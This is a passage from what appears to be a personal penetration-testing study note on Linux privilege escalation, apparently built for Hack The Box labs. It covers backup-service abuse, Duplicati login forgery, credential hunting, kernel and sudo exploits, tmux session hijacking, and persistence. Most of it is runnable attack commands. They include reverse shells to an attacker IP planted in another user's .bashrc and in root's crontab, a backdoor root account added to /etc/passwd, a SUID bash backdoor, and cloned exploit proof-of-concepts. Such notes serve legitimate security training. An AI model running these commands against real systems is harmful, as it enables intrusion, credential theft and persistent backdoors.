ss -tulpn                       # look for 127.0.0.1 admin ports (Duplicati 8200, UrBackup 55414, etc.)
ps aux | grep -Ei 'duplicati|restic|borg|urbackup|bacula|rsnapshot'   # and who runs them (root?)
curl -sI http://127.0.0.1:8200/ # fingerprint → version → known auth/CVE
```

**The primitive:** point a backup job's **source** at a root-only path and its **destination** somewhere you can read; then **restore** with owner/permission preservation **turned off** so the files land world-readable.

```text
Backup  SOURCE = /root/            DEST = /tmp/rootbak     → Run now
Restore PICK   = /tmp/loot         [ ] Restore read/write permissions   ← UNCHECK
On box: cat /tmp/loot/root.txt          # and grab /tmp/loot/.ssh/id_rsa → ssh -i id_rsa root@…
```

> [!tip] **Uncheck "restore permissions."** Files normally restore with their original owner/mode (`root:root 400`) — still unreadable to you. Restoring **without** permission preservation drops them at the default (`root:root ~644`) = world-readable. `/root/.ssh/id_rsa` restored this way gives a real root shell, which beats reading a single flag.

### Containerized service → host-FS mount prefix

If the backup tool runs in a **Docker container**, its filesystem view is the container's, not the host's — but a bind-mount of the host root re-exposes everything under a **path prefix**. The **TargetURL / configured source path gives it away**: a job pointed at `file:///source/opt/…` when there's no `/source` on the box means `/source/` **is** a mount of host `/`.

```text
container /source/  ==  host /         →  /source/root/ = host /root, /source/tmp/x = host /tmp/x
```

Confirm by matching where backup files actually land on the host against the container's target path. Then a service running **as root in the container with host `/` mounted** can back up `/source/root/` and restore it anywhere host-side — full root read/write without ever escaping the container.

### Duplicati (worked example — auth is a file-read, not a crack)

Duplicati's web login (`:8200`) is a **nonce/HMAC challenge**, not a form password — and the secret it checks against, `server-passphrase`, sits in its own config DB. So the "way in" is **reading the passphrase off disk and answering the challenge with it**, never guessing:

```bash
# marcus-readable; no sqlite3 on box → scp to Kali (python3 stdlib reads it too)
scp target:/opt/duplicati/config/Duplicati-server.sqlite .
strings Duplicati-server.sqlite | grep -i passphrase    # Option table: server-passphrase (+ salt)
# Forge login: answer = base64(SHA256(nonce_bytes + b64decode(server-passphrase)))
#   flow (from the app's own login.js): GET / (xsrf cookie) → POST /login.cgi get-nonce=1 → answer → POST /login.cgi
# Drive the UI over a tunnel: ssh -L 8200:127.0.0.1:8200 marcus@target  (see Pivoting note)
```

Once in the console, use the backup/restore primitive above. Two reusable lessons here: **read the app's own client JS** (`login.js` handed over `/login.cgi` + the exact hash algorithm — ended the guessing), and **a secret on disk beats cracking** — the salted hash *is* the credential.

> [!note] The presence-only auth (hold the hash → pass) and the Cacti package-import RCE on the same box are both the [[Exploits/Signature Verification Bypass|CWE-347 pattern]]: a check that trusts material the attacker already controls. Cross-refs: [[Class notes/HTB Academy/CPTS v2 (claude)/Pivoting, Tunneling & Port Forwarding|Pivoting]] (tunnel the localhost admin port), [[Services/Web Services/Docker API|Docker API]].

---

## Credential Hunting

### History files

```bash
cat ~/.bash_history
cat ~/.zsh_history
cat ~/.mysql_history
cat ~/.psql_history
find / -name ".*_history" -readable 2>/dev/null
```

### Config files

```bash
find / -name "*.conf" -readable 2>/dev/null | xargs grep -l "password" 2>/dev/null
find / -name "*.config" -readable 2>/dev/null | xargs grep -l "password" 2>/dev/null
find / -name "*.env" -readable 2>/dev/null | xargs grep -l "password\|secret\|key" 2>/dev/null

# Common locations
cat /var/www/html/config.php
cat /var/www/html/wp-config.php
cat /etc/mysql/mysql.conf.d/mysqld.cnf
find /var/www -name "*.php" | xargs grep -i "password\|passwd\|db_pass" 2>/dev/null
```

### Logs

```bash
# Logs sometimes contain credentials passed as CLI args or in error output
grep -rn "password\|passwd\|token\|secret" /var/log/ 2>/dev/null
ls -la /var/log/
cat /var/log/auth.log       # SSH logins, sudo usage
cat /var/log/syslog
```

### SSH keys / GPG

```bash
find / -name "id_rsa" -o -name "id_ed25519" -o -name "id_ecdsa" 2>/dev/null
find / -name "authorized_keys" 2>/dev/null
find / -name "*.pem" -o -name "*.ppk" 2>/dev/null
cat ~/.ssh/id_rsa
ls -la ~/.ssh/
ls -la ~/.gnupg/            # GPG keys — may unlock encrypted files or password managers
```

### Saved-session credential stores (SSH/RDP clients, password managers)

Connection managers and clients cache **hostnames + usernames + passwords/keys** in a single file — often reachable via an owned-file sweep (`find / -user $(whoami) -type f 2>/dev/null | grep -v '^/proc'`). Hunt these before assuming you're stuck:

```bash
# Solar-PuTTY (SolarWinds) — sessions stored AES-encrypted + base64 under a user passphrase
find / -iname 'sessions-backup.dat' -o -iname 'SolarPutty*' 2>/dev/null   # e.g. /opt/backups/Solar-PuTTY/
# PuTTY (saved sessions incl. proxy passwords) — HKCU\Software\SimonTatham\PuTTY on Windows
# WinSCP.ini / mRemoteNG confCons.xml / KeePass *.kdbx / .git-credentials / .netrc / .aws/credentials
find / \( -iname '*.kdbx' -o -iname 'WinSCP.ini' -o -iname 'confCons.xml' \
       -o -iname '.git-credentials' -o -iname '.netrc' \) 2>/dev/null
```

> [!tip] **Solar-PuTTY `sessions-backup.dat`** decrypts with a **wordlist** — its KDF is weak (SHA1/`PasswordDeriveBytes`, low iterations, **CVE-2020-14005**), unlike a 600k-round PBKDF2. **`head -c 200` it first** — sometimes it's plain JSON, not encrypted. Decrypt with the modernised **[SolarPuttyDecryptV2](https://github.com/Er2oneousbit/SolarPuttyDecryptV2)** fork (fixes an IV-length bug that breaks the original on .NET 6):
> ```bash
> SolarPuttyDecrypt sessions-backup.dat -w /usr/share/wordlists/rockyou.txt   # or: ... sessions-backup.dat <passphrase>
> ```
> The recovered JSON holds `Sessions[]` + `Credentials[]` — hostnames, usernames, and **plaintext passwords / private keys** (HTB *Instant*: yielded the **root** password). A password you cracked elsewhere is worth trying as the store's passphrase — export passphrases get reused.

### Password in scripts / env

```bash
grep -rn "password\|passwd\|secret\|api_key\|token" /home /var/www /opt /etc 2>/dev/null
grep -rn "PASS\|PASSWORD" /etc/environment /etc/profile.d/ 2>/dev/null
cat /proc/*/environ 2>/dev/null | tr '\0' '\n' | grep -i pass     # only YOUR processes: each environ file is mode 0400, owned by the process's user
printenv                    # Current environment variables
```

> [!tip] No shell yet? You can harvest these same env-var secrets with just an **LFI / arbitrary file-read** — read `/proc/self/environ` (the web process) and `/proc/<pid>/environ` (other processes, if readable) for DB creds, API keys, `SECRET_KEY`, and the deploy path. Full technique: [[File Inclusion]] → *`/proc/self/environ`*.

### Writable .bashrc / .bash_profile

```bash
# Check if writable for another user's home
ls -la /home/otheruser/.bashrc
# If so, add reverse shell — fires when that user logs in
echo 'bash -i >& /dev/tcp/10.10.14.x/9001 0>&1' >> /home/otheruser/.bashrc
```

---

## Kernel Exploits

Last resort — can crash the system, use carefully.

### Check kernel version

```bash
uname -r
uname -a
cat /etc/os-release
```

### Get suggestions

```bash
# linux-exploit-suggester
wget https://raw.githubusercontent.com/The-Z-Labs/linux-exploit-suggester/master/linux-exploit-suggester.sh
chmod +x linux-exploit-suggester.sh
./linux-exploit-suggester.sh

# searchsploit on Kali
searchsploit linux kernel <version>
searchsploit linux privilege escalation
```

### Notable kernel exploits

| CVE | Name | Affected versions |
|-----|------|----------------|
| CVE-2025-32463 | sudo `--chroot` NSS load | sudo 1.9.14 – 1.9.17 (fixed 1.9.17p1) |
| CVE-2025-32462 | sudo `-h` host option | sudo < 1.9.17p1 |
| CVE-2024-1086 | nf_tables use-after-free | kernel 5.14 – 6.6 (root cause back to 3.15) |
| CVE-2023-4911 | Looney Tunables (glibc `ld.so`) | glibc 2.34 – 2.38 |
| CVE-2022-0847 | Dirty Pipe | kernel 5.8 – 5.16.11 |
| CVE-2021-4034 | PwnKit (pkexec) | All with Polkit |
| CVE-2021-3156 | Baron Samedit (sudo) | sudo < 1.9.5p2 |
| CVE-2019-14287 | sudo -1 bypass | sudo < 1.8.28 |
| CVE-2019-18634 | sudo pwfeedback | sudo < 1.8.31 |
| CVE-2016-5195 | Dirty COW | kernel 2.6.22 – 4.8.3 |

```bash
# Version checks that decide which of the above are even candidates
uname -r                        # kernel
sudo --version | head -1        # sudo
ldd --version | head -1         # glibc
```

> [!warning] **A headline version is not a patch level — distros backport.** `uname -r` of `5.10.0-20-amd64` reads as "kernel 5.10", but Debian/RHEL **pin major.minor for a release's lifetime and backport security fixes into the third component + `-N` build**. Dirty Pipe was fixed upstream in **5.10.102**; Debian's `5.10.158-2` is patched despite looking like "5.10", and a distro 5.10 can be *better* patched than a mainline 6.x. So: compare the **third number against the upstream fix** *and* the **package version against the distro tracker** (`apt-cache policy linux-image-*`, Debian DSA / RHSA), never the mainline CVE range alone. `searchsploit`-matching on "5.10" yields piles of long-patched CVEs — treat those as candidates to *disprove*, not findings. Same logic for sudo/glibc: a "no sudoers entry" account is still a candidate for Baron Samedit / PwnKit (reachable by any local user), so check the version regardless.

```bash
# --- sudo chroot (CVE-2025-32463) — CISA KEV, works on DEFAULT builds ---
# sudo -R honours config inside a user-controlled chroot, so it loads an
# attacker-supplied NSS module as root. No sudoers entry needed.
git clone https://github.com/kh4sh3i/CVE-2025-32463
# Check first — this is the highest-value modern candidate:
sudo --version | head -1        # 1.9.14 through 1.9.17 → vulnerable

# --- nf_tables (CVE-2024-1086) — also CISA KEV, seen in ransomware ---
# Needs unprivileged user namespaces:
cat /proc/sys/kernel/unprivileged_userns_clone   # Debian/Ubuntu-only sysctl: 1 = allowed
cat /proc/sys/user/max_user_namespaces           # everywhere: 0 = disabled
# Ubuntu 23.10+/24.04 restricts unprivileged userns through AppArmor:
cat /proc/sys/kernel/apparmor_restrict_unprivileged_userns   # 1 = blocked for unconfined binaries
unshare -Ur id                                   # the real test: uid=0 inside = path open
# PoC: https://github.com/Notselwyn/CVE-2024-1086

# --- Looney Tunables (CVE-2023-4911) ---
# Buffer overflow in ld.so via GLIBC_TUNABLES during SUID binary launch
ldd --version | head -1          # glibc 2.34–2.38 → candidate
# PoC: https://github.com/leesh3288/CVE-2023-4911

# --- PwnKit (CVE-2021-4034) — any Linux with an unpatched polkit, regardless of kernel ---
# Patched by every distro in Jan 2022; check: pkexec --version (< 0.120 upstream) / distro package date
git clone https://github.com/ly4k/PwnKit
cd PwnKit && make
./PwnKit

# --- Dirty Pipe (kernel 5.8 – 5.16.11) ---
# Overwrites SUID binary with shellcode → root shell
# PoC: https://github.com/AlexisAhmed/CVE-2022-0847-DirtyPipe-Exploits

# --- Baron Samedit (sudo < 1.9.5p2) ---
# Heap overflow in sudo — NOPASSWD not needed
# PoC: https://github.com/blasty/CVE-2021-3156

# --- sudo -1 bypass (sudo < 1.8.28) ---
# If (ALL, !root) in sudoers:
sudo -u#-1 /bin/bash
```

> [!tip] Check **sudo and glibc versions before the kernel**. The sudo and glibc bugs (CVE-2025-32463, CVE-2023-4911, CVE-2021-3156) are userland — they're clean, reliable, and don't risk a panic, whereas kernel exploits do. A fully patched kernel on a box running sudo 1.9.15 is still an easy root.

> [!warning] Kernel exploits can panic the host and drop your shell along with everyone else's. On a real engagement they're the last resort, after sudo/SUID/capabilities/cron have all come up empty — and worth flagging to the client before you fire one.

---

## Hijacking tmux / screen Sessions

A **detached** terminal multiplexer session keeps running as the user who started it. Attaching to it gives you an interactive shell **as that user** — no password, no exploit, no SUID. Admins habitually leave a root tmux running for long jobs, so this is a clean and very common privesc when the socket permissions are sloppy.

### 1. Find the socket

tmux communicates over a **Unix domain socket**, by default `/tmp/tmux-<UID>/default` (UID `0` = root). A shared/misconfigured session is usually created explicitly with `-S` somewhere else.

```bash
# Default socket directories — note the UID in the dirname
ls -la /tmp/tmux-*/

# Is a tmux running, and as whom? The -S argument reveals a non-default socket path
ps aux | grep -i '[t]mux'
ps -eo user,pid,cmd | grep -i '[t]mux'

# Hunt sockets anywhere on disk
find / -type s 2>/dev/null | grep -iE 'tmux|screen'
find / -name '*tmux*' -o -name '*screen*' 2>/dev/null | grep -v proc
```

### 2. Check whether you can actually use it

This is the whole ballgame — you need **read+write** on the socket:

```bash
ls -la /tmp/tmux-0/default          # root's default socket
# srw-rw---- 1 root devs 0 Aug 13 10:22 /tmp/tmux-0/default
#      ^^^^ group rw + you in `devs` = you win

id                                   # are you in that group?
```

| Socket mode | Owner/group | Exploitable? |
|---|---|---|
| `srw-rw-rw-` | root:root | ✅ on tmux **< 3.3**; on 3.3+ only if the owner also ran `server-access -a <you>` |
| `srw-rw----` | root:`<group>` | ✅ same rule — group rw **and** (tmux ≥3.3) a `server-access` grant |
| `srw-rw----` | root:root | ❌ need to be root already |
| `srwx------` | root:root | ❌ default-safe |

> [!warning] **Two gates, not one.** (1) **Path:** default sockets live in `/tmp/tmux-<UID>/`, which tmux creates mode `0700`, so you can't even reach another user's *default* socket. Hijackable sessions are almost always custom `-S` paths. (2) **tmux ≥ 3.3 checks the peer's UID:** only the server owner and root may connect unless the owner granted access with `server-access -a <user>` (per `man tmux`, tmux 3.7c here). A world-writable socket on a modern tmux refuses you. Check the version (`tmux -V` on the box, or the binary's mtime) and look for `server-access` in the owner's `~/.tmux.conf` or scrollback.

### 3. Recon the scrollback first (passive — do this before attaching)

Before you touch their live terminal, **scrape the session's scrollback**. `capture-pane` reads the history of a *detached* session without disturbing it — completely invisible to the owner — and their command history routinely hands you a password or the escalation path outright.

```bash
# Dump a session's full scrollback to stdout. -S - = start of history, -E - = through the bottom.
tmux -S <socket> capture-pane -pt sadm_session -S - -E -

# (Your -S -32768 works too — it's just a bounded line count vs. "-" = all history.)

# Grep straight for secrets
tmux -S <socket> capture-pane -pt sadm_session -S - | grep -iE 'pass|pw|secret|token|key|sudo|mysql|ssh|curl|-u '

# Each window/pane has its OWN scrollback — enumerate, then capture each
tmux -S <socket> list-panes -s -t sadm_session -F '#{window_index}.#{pane_index} #{pane_current_command}'
tmux -S <socket> capture-pane -pt sadm_session:0.0 -S -    # repeat per pane
```

**Hunt for:** passwords typed *inline* (`mysql -p<pw>`, `curl -u u:p`, `sshpass`, `echo pw | sudo -S`), secrets in file output they viewed, and — most importantly — **evidence they run `sudo`** (sets up the cached-session trick below). Interactive password *prompts* won't appear (they don't echo).

### 4. Attach

```bash
# List sessions on that socket first (confirms access without disturbing anything)
tmux -S /tmp/tmux-0/default ls

# Attach → you are now that user
tmux -S /tmp/tmux-0/default attach

# Attach a specific session by name/number
tmux -S /shared/dev_sess attach -t 0

# Verify
id && whoami
```

> [!tip] **Ride a cached sudo timestamp.** `sudo` caches credentials per-tty for ~15 min. If the scrollback (step 3) shows the owner recently ran `sudo`, then once attached, `sudo` may not reprompt — you inherit their auth straight to root:
> ```bash
> sudo -n true && echo "CACHED — passwordless sudo is live" ; sudo -i
> ```
> `sudo -n` tests non-interactively so it won't hang on a prompt if the cache has expired. This is frequently *the* intended path on session-hijack boxes.

> [!tip] Use `tmux -S <socket> ls` before `attach`. If the socket is dead or unreadable you get a clean error instead of a hung terminal, and the listing tells you whether a session even exists to hijack.

> [!warning] **Attaching is not passive** — you share the *live* terminal with whoever else is attached. They see your keystrokes and you see theirs. On an engagement, prefer `tmux -S <sock> new-session -d 'id > /tmp/out'` to run a single command in a new detached session, or `send-keys -t <sess> '<cmd>' Enter` to fire one command — rather than joining the admin's live window. Use `attach -r` (read-only) if you only need to observe.

### GNU screen equivalent

```bash
# List sessions belonging to other users
screen -ls
ls -la /run/screen/            # or /var/run/screen/S-<user>/

# Attach (-x = multi-attach to an already-attached session, -r = reattach detached)
screen -r <pid>.<session>
screen -x root/<session>
# Cross-user attach (-x user/session) only works if screen is SUID-root AND the owner enabled
# `multiuser on` + `acladd <you>`. Otherwise your own UID can only reach your own sessions.
```

> [!note] Old **setuid** `screen` builds (notably 4.5.0, CVE-2017-5618) had an arbitrary-file-write → root bug. Check `ls -la $(which screen)` for the SUID bit and `screen -v` for the version — that's a different, much more powerful bug than socket hijacking.

**Hardening (for the report):** tmux sockets should be mode `0700` under a per-user directory; never `chmod 777` a socket or place a shared session in a group-writable path. Root should not leave detached sessions running on multi-user hosts.

---

## Logrotate Exploitation

If logrotate runs as root and logs are in a writable location:

```bash
# Check logrotate config
cat /etc/logrotate.conf
ls /etc/logrotate.d/
# If a log file you can write to is rotated, use logrotten:
# https://github.com/whotwagner/logrotten
```

---

## Weak File Permissions Summary

```bash
# World-writable files NOT in /proc, /sys, /dev
find / -perm -o+w -type f -not -path "/proc/*" -not -path "/sys/*" -not -path "/dev/*" 2>/dev/null

# World-writable directories
find / -perm -o+w -type d -not -path "/proc/*" -not -path "/sys/*" -not -path "/dev/*" 2>/dev/null

# Files owned by current user but run by root (scripts in cron, services)
find / -user $(whoami) -type f 2>/dev/null | grep -v "^/proc\|^/sys\|^/home/$(whoami)"

# Unowned files (orphaned — may indicate removed user)
find / -nouser -o -nogroup 2>/dev/null | grep -v "^/proc\|^/sys"
```

---

## Post-Exploitation — Persistence

```bash
# Add root user to /etc/passwd
echo 'haxroot:$1$hax$<hash>:0:0:root:/root:/bin/bash' >> /etc/passwd

# Add SSH key to /root/.ssh/authorized_keys
mkdir -p /root/.ssh
echo '<your_public_key>' >> /root/.ssh/authorized_keys
chmod 600 /root/.ssh/authorized_keys

# SUID bash backdoor
cp /bin/bash /tmp/.rootbash
chmod +s /tmp/.rootbash
/tmp/.rootbash -p

# Root cron reverse shell — MUST wrap in `bash -c` (cron's /bin/sh=dash can't parse /dev/tcp; see Cron Jobs warning)
echo "* * * * * root bash -c 'bash -i >& /dev/tcp/10.10.14.x/9001 0>&1'" >> /etc/crontab
```

---

## Quick Reference Checklist

```bash
ENUMERATION
[ ] id, whoami, sudo -l
[ ] uname -a, cat /etc/os-release
[ ] cat /etc/passwd — unusual users with shells
[ ] cat /etc/crontab, ls /etc/cron.d/ — root cron jobs
[ ] ps aux | grep root — root-owned processes
[ ] ss -tulpn — local-only listening services
[ ] Run LinPEAS: /tmp/linpeas.sh | tee /tmp/out.txt

SUDO
[ ] sudo -l — what can you run?
[ ] Check GTFOBins for any allowed binary
[ ] Look for env_keep+= in sudo -l (LD_PRELOAD / LD_LIBRARY_PATH / PYTHONPATH …) — sudo strips LD_* otherwise
[ ] sudo -u#-1 if (ALL, !root) policy (CVE-2019-14287)
[ ] sudo version: sudo --version
      < 1.9.5p2        → Baron Samedit (CVE-2021-3156)
      1.9.14 – 1.9.17  → chroot NSS load (CVE-2025-32463) — no sudoers entry needed
[ ] glibc version: ldd --version (2.34–2.38 → Looney Tunables CVE-2023-4911)

SUID / SGID
[ ] find / -perm -u=s -type f 2>/dev/null
[ ] Check GTFOBins for each unusual SUID binary
[ ] strings on custom SUID binaries — look for unqualified commands

CAPABILITIES
[ ] getcap -r / 2>/dev/null
[ ] cap_setuid+ep on any binary → instant root

CRON JOBS
[ ] Check /etc/crontab and /etc/cron.d/
[ ] Run pspy64 — catch cron jobs not visible in crontab
[ ] Check if scripts called by cron are writable
[ ] Check cron PATH for writable dirs before /usr/bin
[ ] Check for wildcard usage in cron commands (tar, rsync, chown, chmod, 7z)
[ ] Root job archives with 7z over a writable dir? → @listfile file-read (see 7-Zip note)

WRITABLE SENSITIVE FILES
[ ] ls -la /etc/passwd /etc/shadow /etc/sudoers
[ ] find / -user root -writable -not -path "/proc/*" 2>/dev/null

NFS
[ ] cat /etc/exports — look for no_root_squash
[ ] showmount -e <target> from attacker

CREDENTIALS
[ ] cat ~/.bash_history, ~/.zsh_history
[ ] grep -r "password" /var/www /home /opt /etc 2>/dev/null
[ ] find / -name "id_rsa" 2>/dev/null
[ ] Check /proc/*/environ for leaked env vars

HIJACKABLE SESSIONS
[ ] ls -la /tmp/tmux-*/ — sockets owned by another UID (tmux-0 = root)
[ ] ps aux | grep '[t]mux' — running as whom, and any -S custom socket path
[ ] find / -type s 2>/dev/null | grep -iE 'tmux|screen'
[ ] id — are you in the socket's group? (rw for group) — AND tmux ≥3.3 needs a server-access grant
[ ] tmux -S <socket> ls — list sessions
[ ] tmux -S <socket> capture-pane -pt <sess> -S - | grep -iE 'pass|sudo|key'  ← PASSIVE recon first
[ ] tmux -S <socket> attach   then   sudo -n true && sudo -i   ← ride cached sudo
[ ] screen -ls / ls -la /run/screen/ — same idea for GNU screen

CONTAINERS  (full workflow: [[Techniques/Container Escape]])
[ ] ls /.dockerenv — in Docker?
[ ] id | grep docker — docker group → instant root
[ ] id | grep lxd — LXD group → host FS access
[ ] ls -la /var/run/docker.sock — mounted socket → root on host
[ ] capsh --print — CAP_SYS_ADMIN / SYS_MODULE / DAC_READ_SEARCH → escape

KERNEL (last resort — can panic the host)
[ ] ./linux-exploit-suggester.sh
[ ] Check for PwnKit (pkexec) — works on all distros with Polkit
[ ] Dirty Pipe if kernel 5.8–5.16.11
[ ] nf_tables (CVE-2024-1086) if kernel 5.14–6.6 AND unprivileged userns enabled
      cat /proc/sys/kernel/unprivileged_userns_clone
[ ] Run Metasploit: use post/multi/recon/local_exploit_suggester
```

> See also: [[Windows Priv Esc]] for Windows-specific techniques

---

*Created: 2026-02-27*
*Updated: 2026-10-11*
*Model: claude-opus-5-5*
